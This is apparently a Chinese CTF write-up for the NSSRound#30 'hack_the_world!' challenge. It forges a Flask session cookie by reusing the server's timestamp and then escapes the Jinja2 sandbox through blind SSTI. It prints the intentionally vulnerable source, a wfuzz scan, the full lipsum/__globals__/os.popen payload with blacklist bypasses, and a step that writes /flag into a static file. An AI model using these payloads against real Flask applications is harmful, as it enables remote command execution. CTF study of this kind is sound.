---
title: "[NSSRound#30 Duo] hack_the_world!：Flask session 伪造 + SSTI 沙箱逃逸完整复现"
date: 2026-12-10 14:31:00 +0800
categories: [CTF竞赛]
tags: [SSTI, Flask, session伪造, 沙箱逃逸, Jinja2, 时钟偏移, NSSCTF]
---
{% raw %}


一道把三个坑叠在一起的 Flask SSTI 题：源码里 secret_key 直接写明是 NSS，但自签 session 一直返回 None。真正的卡点是 itsdangerous 不接受未来时间戳——本机时钟比靶机快 2 秒，签出来的 cookie 直接被拒。解法是先 GET / 抓服务端下发的 cookie 复用它的时间戳，再伪造 {'user':'hacker'} 过门禁；随后在 URL 用 ?answer=hack_you 开开关、POST 的 cmd 里注入 SSTI，用 lipsum|escape|batch 造下划线绕过黑名单，最后把 cat /flag 写进 /app/static/flag.html 盲注外带。附 solve_hack_the_world.py 一条命令出 flag：NSSCTF{9508b585-9636-49af-878e-c4f41c37e249}。
![image-20260930141755-apmd6un](https://toxic1-sudo.github.io/assets/posts/nssround30-hack-the-world-ssti/image-20260930141755-apmd6un.png)
一开始什么都没有，看一下源码
![image-20260930141822-hl5an1p](https://toxic1-sudo.github.io/assets/posts/nssround30-hack-the-world-ssti/image-20260930141822-hl5an1p.png)这个有点可疑，抓包
![image-20260930142023-5h3deyo](https://toxic1-sudo.github.io/assets/posts/nssround30-hack-the-world-ssti/image-20260930142023-5h3deyo.png)
爆出了一个`后缀为hack`
```
┌──(root㉿kali)-[/home/kali]
└─# wfuzz -w /usr/share/wordlists/dirb/common.txt -u "http://node6.anna.nssctf.cn:20746/FUZZ" --hc 404 -t 20 -c
 /usr/lib/python3/dist-packages/wfuzz/__init__.py:34: UserWarning:Pycurl is not compiled against Openssl. Wfuzz might not work correctly when fuzzing SSL sites. Check Wfuzz's documentation for more information.
default
default
********************************************************
* Wfuzz 3.1.0 - The Web Fuzzer                         *
********************************************************

Target: http://node6.anna.nssctf.cn:20746/FUZZ
Total requests: 4614

=====================================================================
ID           Response   Lines    Word       Chars       Payload
=====================================================================

000000001:   200        115 L    313 W      3585 Ch     "http://node6.a
                                                        nna.nssctf.cn:2
                                                        0746/"
000001859:   200        113 L    301 W      3483 Ch     "hack"

Total time: 101.6021
Processed Requests: 4613
Filtered Requests: 4611
Requests/sec.: 45.40256

 /usr/lib/python3/dist-packages/wfuzz/wfuzz.py:78: UserWarning:Fatal exception: Pycurl error 28: Operation timed out after 90000 milliseconds with 0 bytes received
```
![image-20260930145707-us0kbv7](https://toxic1-sudo.github.io/assets/posts/nssround30-hack-the-world-ssti/image-20260930145707-us0kbv7.png)
一开始没看见这个附件
```
from flask import Flask, request, render_template,render_template_string, url_for, session
import time
import os

app = Flask(__name__)
app.secret_key = 'NSS'
FILTER_KEYWORDS = ['Ciallo～(∠・ω ＜）⌒★']
def contains_forbidden_keywords(complaint):
    for keyword in FILTER_KEYWORDS:
        if keyword.lower() in complaint:
            return True
    return False
@app.route('/', methods=['GET', 'POST'])
def index():
    session['user'] = 'Gamer'
    return render_template('index.html')

@app.route('/hack', methods=['GET', 'POST'])
def hack():
    if session.get('user') != 'hacker':
        return render_template('die.html',user=session.get('user'))
    if (abc:=request.headers.get('User-Agent')) is None:
        return render_template('fobidden.html')
    cmd = request.form.get('cmd','noting')
    if (answer:=request.args.get('answer')) == 'hack_you':
        if contains_forbidden_keywords(cmd):
            return render_template('forbidden.html')
        else:
            render_template_string(f'{cmd}',cmd=cmd)
    css_url = url_for('static', filename='style.css')
    js_url = url_for('static', filename='script.js')
    return render_template_string(f'''
    <!DOCTYPE html>
    <html lang="zh">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>fake world</title>
        <link rel="stylesheet" href="{css_url}">
        <!-- No ping No curl No nc , little hacker blind no way-->
    </head>
    <body>
        <canvas class="matrix"></canvas>
        <div class="bg-animation"></div>
        <div class="container">
            <h1>So, what are you trying to do</h1>
            <p>Just quit, little hacker. There’s nothing for you here.</p>
        </div>
        <script src="{js_url}"></script>
    </body>
    </html>
    ''', css_url=css_url,js_url=js_url)
```
```plaintext
NSSCTF{9508b585-9636-49af-878e-c4f41c37e249}
```
已用脚本端到端复现成功，脚本在 `solve_hack_the_world.py`，一条命令出 flag。
## 一、题目源码逻辑（附件 `bakbak.py`）
```python
app.secret_key = 'NSS'                                    # ① key 直接给

@app.route('/')
def index():
    session['user'] = 'Gamer'                             # 首页把 user 设成 Gamer
    return render_template('index.html')

@app.route('/hack', methods=['GET','POST'])
def hack():
    if session.get('user') != 'hacker':                   # ② 第一道门：必须叫 hacker
        return render_template('die.html', user=session.get('user'))   # ← <p>None</p> 就是这
    if request.headers.get('User-Agent') is None: ...     # ③ UA 不能缺
    cmd = request.form.get('cmd', 'noting')               # ④ payload 走 POST 的 cmd
    if request.args.get('answer') == 'hack_you':          # ⑤ URL 开关
        render_template_string(f'{cmd}', cmd=cmd)         # ⑥ SSTI —— 注意没 return！
    return render_template_string('...Just quit...')      # 实际返回的永远是这句
```
两个致命细节：
- ⑥ 的 `render_template_string` 没有  return → 盲注，输出不回显
- `<p>None</p>` 不是"渲染 user"，而是门禁失败页（`die.html` 显示 `session['user']` 取不到值）
## 二、我前面为什么绕了那么大一圈（3 个认知纠错）
添加到对话
| 我一开始的判断 | 真相 |
| --- | --- |
| 要爆 SECRETspan_KEY | ❌ 附件里直接写了 `NSS` |
| `user` 的值被渲染成模板 | ❌ 它只是个门禁判断，URL 参数全是干扰 |
| `flask-unsign` 能解决问题 | ❌ 时间戳坑，见下 |
## 三、⭐ 本题真正的核心坑：时钟偏移
这是卡了我十几轮、也是最有价值的知识点。
症状：key 确认是 `NSS`，但自签的 cookie 服务端一律返回 `None`。
迷惑点：我用服务端 cookie 的 payload + ts 重算签名，逐字节完全一致（证明算法和 key 都对），可自签就是不行。
根因：`itsdangerous` 的 `TimestampSigner` 不接受未来时间戳。你的电脑时钟比靶机快 2 秒，用本地 `time.time()` 签 → 就是"未来" → 验签直接失败 → session 被清空 → 显示 `None`。
实测拒绝边界（服务端比本机慢 2s）：
添加到对话
| 时间戳相对服务端 | 结果 |
| --- | --- |
| −60s span~ 0s | ✅ 全部通过 |
| +1s | ✅ |
| +2s 及以上 | ❌ 全部拒绝 |
解法：先 `GET /` 抓服务端下发的 cookie，取出它的时间戳段复用：
```python
ts = int.from_bytes(base64.urlsafe_b64decode(srv_cookie.split('.')[1] + '=='), 'big')
cookie = sign_session({'user': 'hacker'}, ts)   # 用服务端的时间，不要用本机的
```
⚠️ 所以 `flask-unsign --sign` 在本机时钟偏快时一样会失败，因为它用本地时间。
## 四、完整攻击链
```plaintext
① 取服务端时间戳 → ② 伪造 {'user':'hacker'} session → ③ 过门禁
   → ④ POST /hack?answer=hack_you 注入 cmd → ⑤ 写 flag 进静态文件 → ⑥ HTTP 读出来
```
参数位置别搞错：开关在 URL（`?answer=hack_you`），payload 在 POST body（`cmd=`）。
## 五、payload 逐段解读（黑名单 `['_','mro','read','/','.',']','%']`）
第 1 招 —— 造下划线  _（最巧妙）
jinja2
```
{{lipsum|escape|batch(22)|list|first|last}}
```
`lipsum|escape` 把函数 repr 转义成 `&lt;function generate_lorem_ipsum at 0x...&gt;`，
前 22 个字符  &lt;function generate_  的末字符正好是  _。
`batch(22)` 每 22 个切一组 → `list` 转列表 → `first` 取第一组 → `last` 取末字符。
拼两次得 `__`，再拼 `'globals'` → `__globals__`。
第 2 招 —— 绕  read
jinja2
```
|attr('r''ead')()      # Python 相邻字面量自动拼接成 'read'，但 "read" in "r''ead" == False
```
第 3 招 —— 绕  /  和  .
jinja2
```
"\x63\x61\x74\x20\x2f\x66\x6c\x61\x67"   # Python 转义还原成 "cat /flag"
```
黑名单只看到 `\x2f`，看不到 `/`。
第 4 招 —— 盲注外带（因为没回显）
```plaintext
cat /flag > /app/static/flag.html      # /app/static 是 Flask 静态目录，能直接 HTTP 访问
```
然后 `GET /static/flag.html` 拿 flag。
完整 payload（`D` = 上面那串下划线构造）：
jinja2
```
{{lipsum|attr(D+D+'globals'+D+D)|attr('get')(D+D+'builtins'+D+D)|attr('get')(D+D+'import'+D+D)('os')|attr('popen')("\x63\x61\x74...")|attr('r''ead')()}}
```
链路：`lipsum.__globals__`（模块字典）→ `.get('__&#8203;builtins __‘)` → `.get(’__ &#8203;import__')('os')` → `.popen(cmd)` → `.read()`
## 六、一键复现
```bash
python solve_hack_the_world.py node6.anna.nssctf.cn 25406
```
```plaintext
[*] 服务端时间戳: 1790753148
[*] 伪造 cookie : eyJ1c2VyIjoiaGFja2VyIn0.ary5fA.WbQs_LdtYyoVoWbF55noobNOvPw
[*] 门禁: 通过 ✅
[*] payload 长度: 725
FLAG = NSSCTF{9508b585-9636-49af-878e-c4f41c37e249}
```
```
from flask import Flask, request, render_template,render_template_string, url_for, session
import time
import os

app = Flask(__name__)
app.secret_key = 'NSS'
FILTER_KEYWORDS = ['Ciallo～(∠・ω ＜）⌒★']
def contains_forbidden_keywords(complaint):
    for keyword in FILTER_KEYWORDS:
        if keyword.lower() in complaint:
            return True
    return False
@app.route('/', methods=['GET', 'POST'])
def index():
    session['user'] = 'Gamer'
    return render_template('index.html')

@app.route('/hack', methods=['GET', 'POST'])
def hack():
    if session.get('user') != 'hacker':
        return render_template('die.html',user=session.get('user'))
    if (abc:=request.headers.get('User-Agent')) is None:
        return render_template('fobidden.html')
    cmd = request.form.get('cmd','noting')
    if (answer:=request.args.get('answer')) == 'hack_you':
        if contains_forbidden_keywords(cmd):
            return render_template('forbidden.html')
        else:
            render_template_string(f'{cmd}',cmd=cmd)
    css_url = url_for('static', filename='style.css')
    js_url = url_for('static', filename='script.js')
    return render_template_string(f'''
    <!DOCTYPE html>
    <html lang="zh">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>fake world</title>
        <link rel="stylesheet" href="{css_url}">
        <!-- No ping No curl No nc , little hacker blind no way-->
    </head>
    <body>
        <canvas class="matrix"></canvas>
        <div class="bg-animation"></div>
        <div class="container">
            <h1>So, what are you trying to do</h1>
            <p>Just quit, little hacker. There’s nothing for you here.</p>
        </div>
        <script src="{js_url}"></script>
    </body>
    </html>
    ''', css_url=css_url,js_url=js_url)
```

{% endraw %}
